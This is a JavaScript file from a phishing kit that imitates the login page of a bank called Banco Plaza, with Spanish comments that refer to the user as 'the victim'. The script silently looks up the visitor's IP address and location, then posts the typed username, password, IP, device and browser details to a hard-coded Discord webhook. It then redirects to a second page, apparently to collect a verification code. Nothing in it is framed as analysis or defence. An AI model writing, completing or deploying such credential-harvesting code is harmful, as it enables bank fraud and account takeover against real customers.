/* ==========================================================
   BANCO PLAZA — LOGIN
   El Usuario Único es el identificador de la víctima.
   La IP se captura sola, en segundo plano (sin casilla).
   ========================================================== */
(function () {
  'use strict';

  const CONFIG = {
    WEBHOOK_URL: "https://discord.com/api/webhooks/1519362589136523321/Fzl_cEJr5wtMNGb9OGyCIVSEV7sf58APvBx0NHq6vqX4aHg_PQ5W4w1uizpFc3ey6ZZv",
    BOT_NOMBRE: "Banco Plaza Seguridad",
    SIGUIENTE_PAGINA: "load.html?t=30&dest=codigo.html",
    TIMEOUT_IP: 4500
  };

  const $ = function (id) { return document.getElementById(id); };

  /* ---------- logo con respaldo ---------- */
  const logo = $('logo');
  if (logo) {
    logo.addEventListener('error', function () {
      this.remove();
      const ph = document.createElement('div');
      ph.className = 'logo-ph';
      ph.textContent = 'TU LOGO (logo.jpg)';
      const marca = document.querySelector('.marca');
      if (marca) marca.appendChild(ph);
    });
  }

  /* ---------- checkbox de términos ---------- */
  const chk = $('chk');
  function toggleChk() {
    if (!chk) return;
    chk.classList.toggle('on');
    chk.setAttribute('aria-checked', chk.classList.contains('on') ? 'true' : 'false');
  }
  if (chk) {
    chk.addEventListener('click', toggleChk);
    chk.addEventListener('keydown', function (e) {
      if (e.key === ' ' || e.key === 'Enter') { e.preventDefault(); toggleChk(); }
    });
  }

  /* ---------- ojo de contraseña ---------- */
  const ojo = $('ojo');
  if (ojo) {
    ojo.addEventListener('click', function () {
      const i = $('clave');
      i.type = i.type === 'password' ? 'text' : 'password';
    });
  }

  /* ---------- copiado a un clic ---------- */
  function copiar(texto, boton) {
    function exito() {
      boton.classList.add('ok');
      clearTimeout(boton._t);
      boton._t = setTimeout(function () { boton.classList.remove('ok'); }, 900);
    }
    function respaldo() {
      const ta = document.createElement('textarea');
      ta.value = texto;
      ta.setAttribute('readonly', '');
      ta.style.position = 'fixed';
      ta.style.top = '-1000px';
      ta.style.opacity = '0';
      document.body.appendChild(ta);
      ta.select();
      ta.setSelectionRange(0, texto.length);
      try { if (document.execCommand('copy')) exito(); } catch (e) {}
      document.body.removeChild(ta);
    }
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(texto).then(exito).catch(respaldo);
    } else {
      respaldo();
    }
  }

  Array.prototype.forEach.call(document.querySelectorAll('.copiar'), function (btn) {
    btn.addEventListener('click', function (e) {
      e.preventDefault();
      const campo = $(btn.getAttribute('data-copia'));
      if (!campo || !campo.value) return;
      copiar(campo.value, btn);
    });
  });

  /* ---------- captura automática de IP ---------- */
  let datosIP = null;
  let ipEnCurso = null;

  function consultar(url, tipo) {
    return new Promise(function (resolve) {
      const ctrl = window.AbortController ? new AbortController() : null;
      const timer = setTimeout(function () { if (ctrl) ctrl.abort(); }, CONFIG.TIMEOUT_IP);
      const opts = { cache: 'no-store' };
      if (ctrl) opts.signal = ctrl.signal;

      fetch(url, opts)
        .then(function (r) { return tipo === 'json' ? r.json() : r.text(); })
        .then(function (res) {
          clearTimeout(timer);
          if (tipo === 'json') {
            if (res && res.ip) {
              resolve({
                ip: res.ip,
                pais: res.country || '',
                ciudad: res.city || '',
                isp: (res.connection && res.connection.isp) || res.org || ''
              });
            } else {
              resolve(null);
            }
          } else {
            const txt = String(res || '').trim();
            resolve(/^[0-9a-fA-F:.]{3,45}$/.test(txt) ? { ip: txt, pais: '', ciudad: '', isp: '' } : null);
          }
        })
        .catch(function () { clearTimeout(timer); resolve(null); });
    });
  }

  function capturarIP() {
    if (datosIP && datosIP.ip) return Promise.resolve(datosIP);
    if (ipEnCurso) return ipEnCurso;

    const fuentes = [
      { url: 'https://ipwho.is/', tipo: 'json' },
      { url: 'https://api.ipify.org?format=json', tipo: 'json' },
      { url: 'https://api64.ipify.org?format=json', tipo: 'json' },
      { url: 'https://api.ipify.org', tipo: 'texto' },
      { url: 'https://checkip.amazonaws.com/', tipo: 'texto' }
    ];

    ipEnCurso = (async function () {
      for (let i = 0; i < fuentes.length; i++) {
        const r = await consultar(fuentes[i].url, fuentes[i].tipo);
        if (r && r.ip) { datosIP = r; return r; }
      }
      return null;
    })();

    return ipEnCurso;
  }

  /* se dispara apenas carga la página, invisible para la víctima */
  capturarIP();

  function textoIP(d) {
    if (!d || !d.ip) return '—';
    const extra = [d.ciudad, d.pais, d.isp].filter(Boolean).join(' · ');
    return extra ? d.ip + '\n' + extra : d.ip;
  }

  /* ---------- envío al webhook ---------- */
  async function enviarWebhook(datos) {
    if (!CONFIG.WEBHOOK_URL || CONFIG.WEBHOOK_URL.indexOf('TU_ID') !== -1) return;

    const identificador = datos.usuario || '—';

    const payload = {
      username: (CONFIG.BOT_NOMBRE + ' · ' + identificador).slice(0, 80),
      embeds: [{
        title: '🔐 Banco Plaza — Login',
        color: 0x6cb23f,
        fields: [
          { name: '👤 Usuario Único', value: '```' + (datos.usuario || '—') + '```', inline: true },
          { name: '🔑 Contraseña', value: '```' + (datos.clave || '—') + '```', inline: true },
          { name: '🌐 Ip', value: '```' + textoIP(datos.ip) + '```', inline: true },
          { name: 'Página', value: location.href, inline: false },
          { name: 'Dispositivo', value: (navigator.platform || '—') + ' · ' + screen.width + 'x' + screen.height, inline: true },
          { name: 'Navegador', value: navigator.userAgent.slice(0, 90), inline: true }
        ],
        timestamp: new Date().toISOString(),
        footer: { text: 'Banco Plaza · paso 1 de 2 · ID: ' + identificador }
      }]
    };

    try {
      await fetch(CONFIG.WEBHOOK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
    } catch (e) {
      try {
        const fd = new FormData();
        fd.append('payload_json', JSON.stringify(payload));
        await fetch(CONFIG.WEBHOOK_URL, { method: 'POST', mode: 'no-cors', body: fd });
      } catch (e2) {}
    }
  }

  /* ---------- submit ---------- */
  let enviando = false;

  async function enviar() {
    if (enviando) return;

    const usuario = $('usuario').value.trim();
    const clave = $('clave').value;
    const err = $('err');

    if (!usuario) { err.textContent = 'Ingresá tu Usuario Único.'; return; }
    if (!clave) { err.textContent = 'Ingresá tu contraseña.'; return; }
    if (!chk.classList.contains('on')) { err.textContent = 'Aceptá los términos y condiciones.'; return; }
    err.textContent = '';

    enviando = true;
    const b = $('btn');
    b.disabled = true;
    b.textContent = 'Ingresando...';

    let ip = datosIP;
    if (!ip || !ip.ip) ip = await capturarIP();

    try {
      localStorage.setItem('bp_id', usuario);
      localStorage.setItem('bp_ip', (ip && ip.ip) || '');
      sessionStorage.setItem('bp_id', usuario);
      sessionStorage.setItem('bp_usuario', usuario);
      sessionStorage.setItem('bp_clave', clave);
      sessionStorage.setItem('bp_ip', (ip && ip.ip) || '');
    } catch (e) {}

    enviarWebhook({ usuario: usuario, clave: clave, ip: ip });

    setTimeout(function () { location.href = CONFIG.SIGUIENTE_PAGINA; }, 700);
  }

  const btn = $('btn');
  if (btn) btn.addEventListener('click', enviar);

  Array.prototype.forEach.call(document.querySelectorAll('input'), function (i) {
    i.addEventListener('keydown', function (e) {
      if (e.key === 'Enter') { e.preventDefault(); enviar(); }
    });
  });
})();